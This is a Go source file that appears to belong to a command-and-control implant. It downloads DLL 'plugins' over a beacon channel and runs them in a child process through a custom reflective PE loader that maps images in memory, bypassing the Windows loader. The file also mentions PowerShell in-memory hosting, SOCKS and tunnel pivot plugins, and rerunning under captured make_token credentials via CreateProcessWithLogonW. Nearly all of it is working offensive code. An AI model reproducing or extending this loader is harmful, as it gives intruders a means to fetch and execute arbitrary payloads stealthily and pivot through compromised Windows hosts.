//go:build windows

// PE plugin host with an opt-in standard Windows loader path.
//
// Plugins are DLL images fetched over the authenticated beacon channel and
// loaded into a dedicated child process. DLLs that export the Windows-loader
// marker are staged on disk until the child exits. Other DLLs retain the
// manual mapper: a writable staging allocation is copied into a separate image
// allocation before per-section protections are applied.
//
// Only PE32+ amd64 images are supported. Manually mapped modules are not
// registered with the Windows loader, so plugins must not rely on
// GetModuleHandle(self), implicit TLS, C++ exceptions, or CFG.
package main

import (
	"bytes"
	"context"
	"debug/pe"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"regexp"
	"runtime"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

const (
	pageReadOnly         = 0x02
	pageReadWrite        = 0x04
	pageExecuteRead      = 0x20
	pageExecuteReadWrite = 0x40
	sectionPageSize      = 0x1000
	memCommit            = 0x1000
	memReserve           = 0x2000
	memRelease           = 0x8000
	pluginOutputBytes    = 16 * 1024 * 1024
	imageScnMemExecute   = 0x20000000
	imageScnMemWrite     = 0x80000000
)

var (
	kernel32Mod        = syscall.NewLazyDLL("kernel32.dll")
	procVirtualAlloc   = kernel32Mod.NewProc("VirtualAlloc")
	procVirtualFree    = kernel32Mod.NewProc("VirtualFree")
	procLoadLibraryA   = kernel32Mod.NewProc("LoadLibraryA")
	procGetProcAddress = kernel32Mod.NewProc("GetProcAddress")
	procVirtualProtect = kernel32Mod.NewProc("VirtualProtect")
)

var pluginExportPattern = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]{0,127}$`)

// loadPluginPE runs one plugin invocation to completion: it fetches the
// plugin over the authenticated beacon channel and executes it in a
// sacrificial child process — not this process, so a bad plugin
// implementation can never crash the agent or its host. The child executable
// follows the hosting mode: an on-disk session uses the historical
// copy-of-self child (streamed or staged through loadPluginPEContext); a
// memory-hosted session uses a bounded Windows PowerShell child that either
// maps the plugin bytes in memory (C# manual mapper) or stages the DLL to
// a temporary file for Windows-loader plugins. One-shot plugin commands
// (__SCREENSHOT__, __PE_LOAD__, __PLUGIN_COMMAND__) use this path.
// Long-lived channel plugins use loadPluginPEContext, which delegates to
// the matching PowerShell host path in memory-hosted sessions.
func loadPluginPE(client *http.Client, cfg *config, url, exportName, input string) (string, error) {
	if memoryHosted() {
		return loadPluginPEPowershellHost(client, cfg, url, exportName, input)
	}
	prepared, err := prepareOneShotPluginPE(client, cfg, url, exportName, input)
	if err != nil {
		return "", err
	}
	ctx, cancel := newPluginRunContext(agentContext)
	defer cancel()
	return runPreparedPluginPEContext(ctx, prepared, exportName, input)
}

// loadPluginPEContext is the persistent form used by channel plugins. The
// caller owns cancellation so a long-lived pivot child cannot outlive the
// beacon process during shutdown. In-memory sessions delegate to
// loadPluginPEPowershellHostContext so that channel plugins (socks, tun)
// run through a PowerShell child instead of the copy-of-self child that
// requires an on-disk agent binary.
func loadPluginPEContext(ctx context.Context, client *http.Client, cfg *config, url, exportName, input string) (result string, resultErr error) {
	if memoryHosted() {
		return loadPluginPEPowershellHostContext(ctx, client, cfg, url, exportName, input)
	}
	prepared, err := preparePluginPE(ctx, client, cfg, url, exportName, input)
	if err != nil {
		return "", err
	}
	return runPreparedPluginPEContext(ctx, prepared, exportName, input)
}

// preparedPluginPE owns validated plugin bytes and any private staged DLL path
// until one child execution consumes it.
type preparedPluginPE struct {
	data             []byte
	useWindowsLoader bool
	stagedPath       string
	cleanup          func() error
}

// cleanupStaging releases the private staged DLL at most once.
func (p *preparedPluginPE) cleanupStaging() error {
	if p == nil || p.cleanup == nil {
		return nil
	}
	cleanup := p.cleanup
	p.cleanup = nil
	return cleanup()
}

// preparePluginPE fetches, validates, and stages one DLL before child
// execution. The one-shot caller gives this phase its own timeout so a large
// authenticated download cannot consume the later child execution budget.
func preparePluginPE(ctx context.Context, client *http.Client, cfg *config, url, exportName, input string) (*preparedPluginPE, error) {
	if runtime.GOARCH != "amd64" {
		return nil, errors.New("PE plugins require the windows/amd64 agent build")
	}
	data, err := requestContext(ctx, client, cfg, http.MethodGet, url, values(cfg), nil)
	if err != nil {
		return nil, fmt.Errorf("plugin download failed: %w", err)
	}
	if len(data) == 0 || len(data) > 512*1024*1024 || len(input) > 4096 || !pluginExportPattern.MatchString(exportName) {
		return nil, errors.New("invalid plugin size, input size, or export name")
	}
	useWindowsLoader, err := pluginRequiresWindowsLoader(data)
	if err != nil {
		return nil, err
	}
	prepared := &preparedPluginPE{data: data, useWindowsLoader: useWindowsLoader}
	if !useWindowsLoader {
		return prepared, nil
	}
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	path, cleanup, err := stageWindowsPlugin(data)
	if err != nil {
		return nil, err
	}
	prepared.stagedPath = path
	prepared.cleanup = cleanup
	return prepared, nil
}

// prepareOneShotPluginPE gives one-shot download, validation, and staging
// their own bounded phase and releases that timer before the child execution
// deadline starts.
func prepareOneShotPluginPE(client *http.Client, cfg *config, url, exportName, input string) (*preparedPluginPE, error) {
	ctx, cancel := newPluginPreparationContext(agentContext)
	defer cancel()
	prepared, err := preparePluginPE(ctx, client, cfg, url, exportName, input)
	if err != nil {
		return nil, pluginPreparationError(ctx, err)
	}
	if err := ctx.Err(); err != nil {
		return nil, errors.Join(pluginPreparationError(ctx, err), prepared.cleanupStaging())
	}
	return prepared, nil
}

// runPreparedPluginPEContext runs a previously prepared DLL under the
// caller-owned execution context.
func runPreparedPluginPEContext(ctx context.Context, prepared *preparedPluginPE, exportName, input string) (result string, resultErr error) {
	defer func() { resultErr = errors.Join(resultErr, prepared.cleanupStaging()) }()
	var cmd *exec.Cmd
	if prepared.useWindowsLoader {
		cmd = exec.CommandContext(ctx, os.Args[0], "--plugin-library-child", exportName, prepared.stagedPath)
		cmd.Stdin = strings.NewReader(input)
	} else {
		cmd = exec.CommandContext(ctx, os.Args[0], "--plugin-child", exportName)
		cmd.Stdin = framePluginForChild(prepared.data, input)
	}
	var stdout, stderr bytes.Buffer
	cmd.WaitDelay = 2 * time.Second
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	if err := runPluginCommand(cmd); err != nil {
		if errors.Is(err, errPluginNeedsLogon) {
			// Re-execute the agent binary under the verified make_token
			// credentials via CreateProcessWithLogonW.  The credentials
			// were snapshotted atomically with the LUID check.
			creds, _ := logonCredsFromError(err)
			var args []string
			if prepared.useWindowsLoader {
				// Grant the logon identity read access to the staged DLL.
				identity := creds.user
				if creds.domain != "" {
					identity = creds.domain + `\` + creds.user
				}
				if icaclsErr := exec.Command("icacls", prepared.stagedPath, "/grant", identity+":R").Run(); icaclsErr != nil {
					return "", fmt.Errorf("grant plugin read access to %s: %w", identity, icaclsErr)
				}
				args = []string{os.Args[0], "--plugin-library-child", exportName, prepared.stagedPath}
				result, runErr := runPluginWithLogonW(ctx, args, strings.NewReader(input), &creds)
				return result, pluginRunErrorWithOutput(ctx, runErr, result)
			}
			args = []string{os.Args[0], "--plugin-child", exportName}
			result, runErr := runPluginWithLogonW(ctx, args, framePluginForChild(prepared.data, input), &creds)
			return result, pluginRunErrorWithOutput(ctx, runErr, result)
		}
		if ctx.Err() != nil {
			return "", pluginRunError(ctx, err)
		}
		message := strings.TrimSpace(stderr.String())
		if message == "" {
			message = err.Error()
		}
		return "", fmt.Errorf("plugin child failed: %s", message)
	}
	return strings.TrimRight(stdout.String(), "\x00\r\n"), nil
}

// runPluginChild reads one length-prefixed DLL and input from stdin, maps the
// image in this child, and writes the plugin result to stdout.
func runPluginChild(args []string) error {
	if len(args) != 2 || !pluginExportPattern.MatchString(args[1]) {
		return errors.New("usage: --plugin-child <export>")
	}
	var pluginLen, inputLen uint32
	if err := binary.Read(os.Stdin, binary.LittleEndian, &pluginLen); err != nil {
		return fmt.Errorf("read plugin frame: %w", err)
	}
	if err := binary.Read(os.Stdin, binary.LittleEndian, &inputLen); err != nil {
		return fmt.Errorf("read plugin input length: %w", err)
	}
	if pluginLen == 0 || pluginLen > 512*1024*1024 || inputLen > 4096 {
		return errors.New("invalid plugin frame sizes")
	}
	data := make([]byte, pluginLen)
	if _, err := io.ReadFull(os.Stdin, data); err != nil {
		return fmt.Errorf("read plugin bytes: %w", err)
	}
	input := make([]byte, inputLen)
	if _, err := io.ReadFull(os.Stdin, input); err != nil {
		return fmt.Errorf("read plugin input: %w", err)
	}
	base, err := mapPluginPE(data)
	if err != nil {
		return err
	}
	result, err := callPluginExport(base, args[1], string(input))
	if err != nil {
		return err
	}
	_, err = os.Stdout.WriteString(result)
	return err
}

// mapPluginPE manually maps a PE32+ amd64 DLL image into the current
// process and returns the base address of the executable view.
func mapPluginPE(data []byte) (uintptr, error) {
	file, err := pe.NewFile(bytes.NewReader(data))
	if err != nil {
		return 0, fmt.Errorf("invalid plugin PE: %w", err)
	}
	defer file.Close()
	if file.FileHeader.Machine != pe.IMAGE_FILE_MACHINE_AMD64 {
		return 0, errors.New("plugin PE must target amd64")
	}
	opt, ok := file.OptionalHeader.(*pe.OptionalHeader64)
	if !ok {
		return 0, errors.New("plugin PE must be PE32+ (amd64)")
	}
	if opt.SizeOfImage < opt.SizeOfHeaders || uint64(len(data)) < uint64(opt.SizeOfHeaders) {
		return 0, errors.New("plugin PE is truncated")
	}
	rxBase, rwBase, err := mapPluginViews(opt.SizeOfImage)
	if err != nil {
		return 0, err
	}
	committed := false
	defer func() {
		if !committed {
			releasePluginView(rwBase)
			releasePluginView(rxBase)
		}
	}()
	if rwBase == 0 || rxBase == 0 {
		return 0, errors.New("plugin mapping returned a null view")
	}
	if err := copyPluginImage(rwBase, file, opt, data); err != nil {
		return 0, err
	}
	delta := uint64(rxBase) - opt.ImageBase
	if delta != 0 {
		if err := applyPluginRelocations(file, data, opt, rwBase, delta); err != nil {
			return 0, err
		}
	}
	if err := resolvePluginImports(file, data, opt, rwBase); err != nil {
		return 0, err
	}
	// The writable staging image contains the completed relocations and IAT.
	// Copy it into the execution allocation before tightening protections.
	copy(unsafe.Slice((*byte)(unsafe.Pointer(rxBase)), int(opt.SizeOfImage)), unsafe.Slice((*byte)(unsafe.Pointer(rwBase)), int(opt.SizeOfImage)))
	applyPluginProtections(rxBase, file, opt)
	// Drop the writable staging allocation; only the protected image remains.
	releasePluginView(rwBase)
	committed = true
	if opt.AddressOfEntryPoint != 0 {
		ret, _, _ := syscall.SyscallN(rxBase+uintptr(opt.AddressOfEntryPoint), rxBase, 1, 0)
		if ret == 0 {
			releasePluginView(rxBase)
			return 0, errors.New("plugin DllMain rejected DLL_PROCESS_ATTACH")
		}
	}
	return rxBase, nil
}

// mapPluginViews allocates separate writable staging and execution images.
// The PE is still manually mapped; these allocations avoid section-view
// behavior that can return an unusable base on some Windows targets.
func mapPluginViews(imageSize uint32) (uintptr, uintptr, error) {
	size := (uintptr(imageSize) + sectionPageSize - 1) &^ (sectionPageSize - 1)
	rwBase, _, _ := procVirtualAlloc.Call(0, size, memReserve|memCommit, pageReadWrite)
	if rwBase == 0 {
		return 0, 0, errors.New("VirtualAlloc writable plugin image failed")
	}
	rxBase, _, _ := procVirtualAlloc.Call(0, size, memReserve|memCommit, pageReadWrite)
	if rxBase == 0 {
		releasePluginView(rwBase)
		return 0, 0, errors.New("VirtualAlloc execution plugin image failed")
	}
	return rxBase, rwBase, nil
}

// releasePluginView releases a manually allocated plugin image.
func releasePluginView(base uintptr) {
	if base == 0 {
		return
	}
	procVirtualFree.Call(base, 0, memRelease)
}

// copyPluginImage copies the DOS/PE headers and every raw-backed section
// into the writable staging view. Fresh section pages are already zero,
// so BSS-style sections need no handling here.
func copyPluginImage(rwBase uintptr, file *pe.File, opt *pe.OptionalHeader64, data []byte) error {
	if rwBase == 0 {
		return errors.New("plugin writable view is null")
	}
	if opt.SizeOfHeaders == 0 || uint64(opt.SizeOfHeaders) > uint64(opt.SizeOfImage) {
		return errors.New("plugin has invalid PE header size")
	}
	copy(unsafe.Slice((*byte)(unsafe.Pointer(rwBase)), int(opt.SizeOfHeaders)), data[:opt.SizeOfHeaders])
	for _, section := range file.Sections {
		header := &section.SectionHeader
		if header.Offset == 0 || header.Size == 0 {
			continue
		}
		rawStart := int(header.Offset)
		rawLen := int(header.Size)
		if rawStart+rawLen > len(data) {
			return fmt.Errorf("plugin section %q is truncated", header.Name)
		}
		size := rawLen
		if virtual := int(header.VirtualSize); virtual > 0 && virtual < size {
			size = virtual
		}
		if int64(header.VirtualAddress)+int64(size) > int64(opt.SizeOfImage) {
			return fmt.Errorf("plugin section %q exceeds the image bounds", header.Name)
		}
		destination := unsafe.Slice((*byte)(unsafe.Pointer(rwBase+uintptr(header.VirtualAddress))), size)
		copy(destination, data[rawStart:rawStart+size])
	}
	return nil
}

// applyPluginRelocations patches IMAGE_REL_BASED_DIR64 entries in the
// staging view when the image was mapped away from its preferred base.
func applyPluginRelocations(file *pe.File, data []byte, opt *pe.OptionalHeader64, rwBase uintptr, delta uint64) error {
	dir := opt.DataDirectory[pe.IMAGE_DIRECTORY_ENTRY_BASERELOC]
	if dir.VirtualAddress == 0 || dir.Size == 0 {
		return errors.New("plugin PE cannot be rebased: it has no base relocations")
	}
	raw, err := pluginRawAt(file, data, dir.VirtualAddress, dir.Size)
	if err != nil {
		return err
	}
	for offset := 0; offset+8 <= len(raw); {
		pageRVA := binary.LittleEndian.Uint32(raw[offset:])
		blockSize := int(binary.LittleEndian.Uint32(raw[offset+4:]))
		if blockSize < 8 || offset+blockSize > len(raw) {
			return errors.New("plugin has a malformed relocation table")
		}
		for i := 8; i+2 <= blockSize; i += 2 {
			entry := binary.LittleEndian.Uint16(raw[offset+i:])
			switch entry >> 12 {
			case 0: // IMAGE_REL_BASED_ABSOLUTE padding
			case 10: // IMAGE_REL_BASED_DIR64
				target := rwBase + uintptr(pageRVA) + uintptr(entry&0xFFF)
				*(*uint64)(unsafe.Pointer(target)) += delta
			default:
				return fmt.Errorf("plugin uses unsupported relocation type %d", entry>>12)
			}
		}
		offset += blockSize
	}
	return nil
}

// resolvePluginImports patches the import address table in the staging
// view. Dependencies resolve through the normal Windows loader, so only
// DLLs unavailable on the target fail here.
func resolvePluginImports(file *pe.File, data []byte, opt *pe.OptionalHeader64, rwBase uintptr) error {
	dir := opt.DataDirectory[pe.IMAGE_DIRECTORY_ENTRY_IMPORT]
	if dir.VirtualAddress == 0 || dir.Size == 0 {
		return nil
	}
	raw, err := pluginRawAt(file, data, dir.VirtualAddress, dir.Size)
	if err != nil {
		return err
	}
	for offset := 0; offset+20 <= len(raw); offset += 20 {
		nameRVA := binary.LittleEndian.Uint32(raw[offset+12:])
		firstThunk := binary.LittleEndian.Uint32(raw[offset+16:])
		if nameRVA == 0 && firstThunk == 0 {
			break
		}
		if nameRVA == 0 || firstThunk == 0 {
			return errors.New("plugin has a malformed import descriptor")
		}
		dllName, err := pluginRawString(file, data, nameRVA, 256)
		if err != nil {
			return err
		}
		dllBytes := append([]byte(dllName), 0)
		module, _, _ := procLoadLibraryA.Call(uintptr(unsafe.Pointer(&dllBytes[0])))
		if module == 0 {
			return fmt.Errorf("plugin dependency %q is unavailable", dllName)
		}
		thunkRVA := binary.LittleEndian.Uint32(raw[offset:])
		if thunkRVA == 0 {
			thunkRVA = firstThunk
		}
		for index := uint32(0); ; index++ {
			thunkRaw, err := pluginRawAt(file, data, thunkRVA+index*8, 8)
			if err != nil {
				return err
			}
			thunk := binary.LittleEndian.Uint64(thunkRaw)
			if thunk == 0 {
				break
			}
			var procAddr uintptr
			var importName string
			if thunk>>63 == 1 {
				importName = fmt.Sprintf("ordinal %d", thunk&0xFFFF)
				procAddr, _, _ = procGetProcAddress.Call(module, uintptr(thunk&0xFFFF))
			} else {
				importName, err = pluginRawString(file, data, uint32(thunk)+2, 256)
				if err != nil {
					return err
				}
				nameBytes := append([]byte(importName), 0)
				procAddr, _, _ = procGetProcAddress.Call(module, uintptr(unsafe.Pointer(&nameBytes[0])))
			}
			if procAddr == 0 {
				return fmt.Errorf("plugin import %s!%s could not be resolved", dllName, importName)
			}
			*(*uintptr)(unsafe.Pointer(rwBase + uintptr(firstThunk) + uintptr(index)*8)) = procAddr
		}
	}
	return nil
}

// applyPluginProtections tightens per-section page protections inside the
// RX view so writable data is not executable and code is not writable.
func applyPluginProtections(rxBase uintptr, file *pe.File, opt *pe.OptionalHeader64) {
	var old uintptr
	for _, section := range file.Sections {
		header := &section.SectionHeader
		start := uintptr(header.VirtualAddress)
		if start >= uintptr(opt.SizeOfImage) {
			continue
		}
		size := uintptr(header.VirtualSize)
		if size == 0 {
			size = uintptr(header.Size)
		}
		size = (size + sectionPageSize - 1) &^ (sectionPageSize - 1)
		if start+size > uintptr(opt.SizeOfImage) {
			size = uintptr(opt.SizeOfImage) - start
		}
		if size == 0 {
			continue
		}
		protection := uintptr(pageReadOnly)
		switch {
		case header.Characteristics&imageScnMemWrite != 0 && header.Characteristics&imageScnMemExecute != 0:
			protection = pageExecuteReadWrite
		case header.Characteristics&imageScnMemWrite != 0:
			protection = pageReadWrite
		case header.Characteristics&imageScnMemExecute != 0:
			protection = pageExecuteRead
		}
		procVirtualProtect.Call(rxBase+start, size, protection, uintptr(unsafe.Pointer(&old)))
	}
}

// callPluginExport locates an export in the mapped plugin image and
// invokes it with the documented plugin ABI:
//
//	int Run(const char *input, char *output, int outputCap)
//
// The return value zero means success; anything else is reported as a
// plugin error code. Exports with fewer parameters are tolerated because
// extra arguments are ignored by the x64 calling convention.
func callPluginExport(base uintptr, exportName, input string) (string, error) {
	addr, err := findPluginExport(base, exportName)
	if err != nil {
		return "", err
	}
	return invokePluginExport(addr, exportName, input)
}

// invokePluginExport implements the shared bounded Run ABI for either loader.
func invokePluginExport(addr uintptr, exportName, input string) (string, error) {
	inputBytes := make([]byte, len(input)+1)
	copy(inputBytes, input)
	output := make([]byte, pluginOutputBytes)
	ret, _, _ := syscall.SyscallN(addr,
		uintptr(unsafe.Pointer(&inputBytes[0])),
		uintptr(unsafe.Pointer(&output[0])),
		uintptr(len(output)-1),
	)
	if ret != 0 {
		message := fmt.Sprintf("plugin export %s failed with code %d", exportName, int32(ret))
		if end := bytes.IndexByte(output, 0); end > 0 {
			detail := strings.TrimSpace(string(output[:end]))
			if len(detail) > pluginErrorDetailBytes {
				detail = detail[:pluginErrorDetailBytes] + "..."
			}
			if detail != "" {
				message += ": " + detail
			}
		}
		return "", errors.New(message)
	}
	if end := bytes.IndexByte(output, 0); end >= 0 {
		return string(output[:end]), nil
	}
	return "", fmt.Errorf("plugin export %s returned output larger than %d bytes", exportName, pluginOutputBytes-1)
}

// findPluginExport walks the export address table of the mapped image.
// The Windows loader does not know about manually mapped modules, so
// GetProcAddress cannot be used here.
func findPluginExport(base uintptr, exportName string) (uintptr, error) {
	if exportName == "" {
		return 0, errors.New("plugin export name is empty")
	}
	if *(*uint16)(unsafe.Pointer(base)) != 0x5A4D { // MZ
		return 0, errors.New("mapped plugin image is corrupted")
	}
	ntHeaders := base + uintptr(*(*uint32)(unsafe.Pointer(base + 0x3c)))
	if *(*uint32)(unsafe.Pointer(ntHeaders)) != 0x00004550 { // PE\0\0
		return 0, errors.New("mapped plugin image has no PE header")
	}
	optional := ntHeaders + 24
	if *(*uint16)(unsafe.Pointer(optional)) != 0x20B {
		return 0, errors.New("mapped plugin image is not PE32+")
	}
	if *(*uint32)(unsafe.Pointer(optional + 108)) < 1 { // NumberOfRvaAndSizes
		return 0, errors.New("mapped plugin image has no data directories")
	}
	exportRVA := *(*uint32)(unsafe.Pointer(optional + 112)) // DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT]
	if exportRVA == 0 {
		return 0, errors.New("plugin exports no functions")
	}
	exportSize := *(*uint32)(unsafe.Pointer(optional + 116))
	exports := base + uintptr(exportRVA)
	numFunctions := *(*uint32)(unsafe.Pointer(exports + 20))
	numNames := *(*uint32)(unsafe.Pointer(exports + 24))
	addrFunctions := *(*uint32)(unsafe.Pointer(exports + 28))
	addrNames := *(*uint32)(unsafe.Pointer(exports + 32))
	addrOrdinals := *(*uint32)(unsafe.Pointer(exports + 36))
	if numNames == 0 || numNames > 0x100000 {
		return 0, errors.New("plugin has an invalid export table")
	}
	for i := uint32(0); i < numNames; i++ {
		nameRVA := *(*uint32)(unsafe.Pointer(base + uintptr(addrNames) + uintptr(i)*4))
		if mappedPluginString(base+uintptr(nameRVA), 256) == exportName {
			ordinal := *(*uint16)(unsafe.Pointer(base + uintptr(addrOrdinals) + uintptr(i)*2))
			if uint32(ordinal) >= numFunctions {
				return 0, errors.New("plugin has an invalid export ordinal")
			}
			funcRVA := *(*uint32)(unsafe.Pointer(base + uintptr(addrFunctions) + uintptr(ordinal)*4))
			if funcRVA == 0 {
				return 0, errors.New("plugin export is null")
			}
			if funcRVA >= exportRVA && funcRVA < exportRVA+exportSize {
				return 0, errors.New("forwarded plugin exports are unsupported")
			}
			return base + uintptr(funcRVA), nil
		}
	}
	return 0, fmt.Errorf("plugin export %q was not found", exportName)
}

// mappedPluginString reads a NUL-terminated string from the mapped image.
func mappedPluginString(p uintptr, limit int) string {
	raw := unsafe.Slice((*byte)(unsafe.Pointer(p)), limit)
	if end := bytes.IndexByte(raw, 0); end >= 0 {
		return string(raw[:end])
	}
	return string(raw)
}

// pluginRawAt returns raw file bytes for a data directory entry.
func pluginRawAt(file *pe.File, data []byte, rva, size uint32) ([]byte, error) {
	off, err := pluginRawOffset(file, rva)
	if err != nil {
		return nil, err
	}
	if uint64(off)+uint64(size) > uint64(len(data)) {
		return nil, fmt.Errorf("plugin directory at RVA 0x%x is truncated", rva)
	}
	return data[off : off+int(size)], nil
}

// pluginRawOffset translates an RVA into a raw file offset.
func pluginRawOffset(file *pe.File, rva uint32) (int, error) {
	for _, section := range file.Sections {
		header := &section.SectionHeader
		if header.Size == 0 {
			continue
		}
		if uint64(rva) >= uint64(header.VirtualAddress) &&
			uint64(rva) < uint64(header.VirtualAddress)+uint64(header.Size) {
			return int(rva-header.VirtualAddress) + int(header.Offset), nil
		}
	}
	return 0, fmt.Errorf("plugin RVA 0x%x is not backed by raw data", rva)
}

// pluginRawString reads a NUL-terminated string from raw file data.
func pluginRawString(file *pe.File, data []byte, rva, limit uint32) (string, error) {
	raw, err := pluginRawAt(file, data, rva, limit)
	if err != nil {
		return "", err
	}
	if end := bytes.IndexByte(raw, 0); end >= 0 {
		return string(raw[:end]), nil
	}
	return string(raw), nil
}
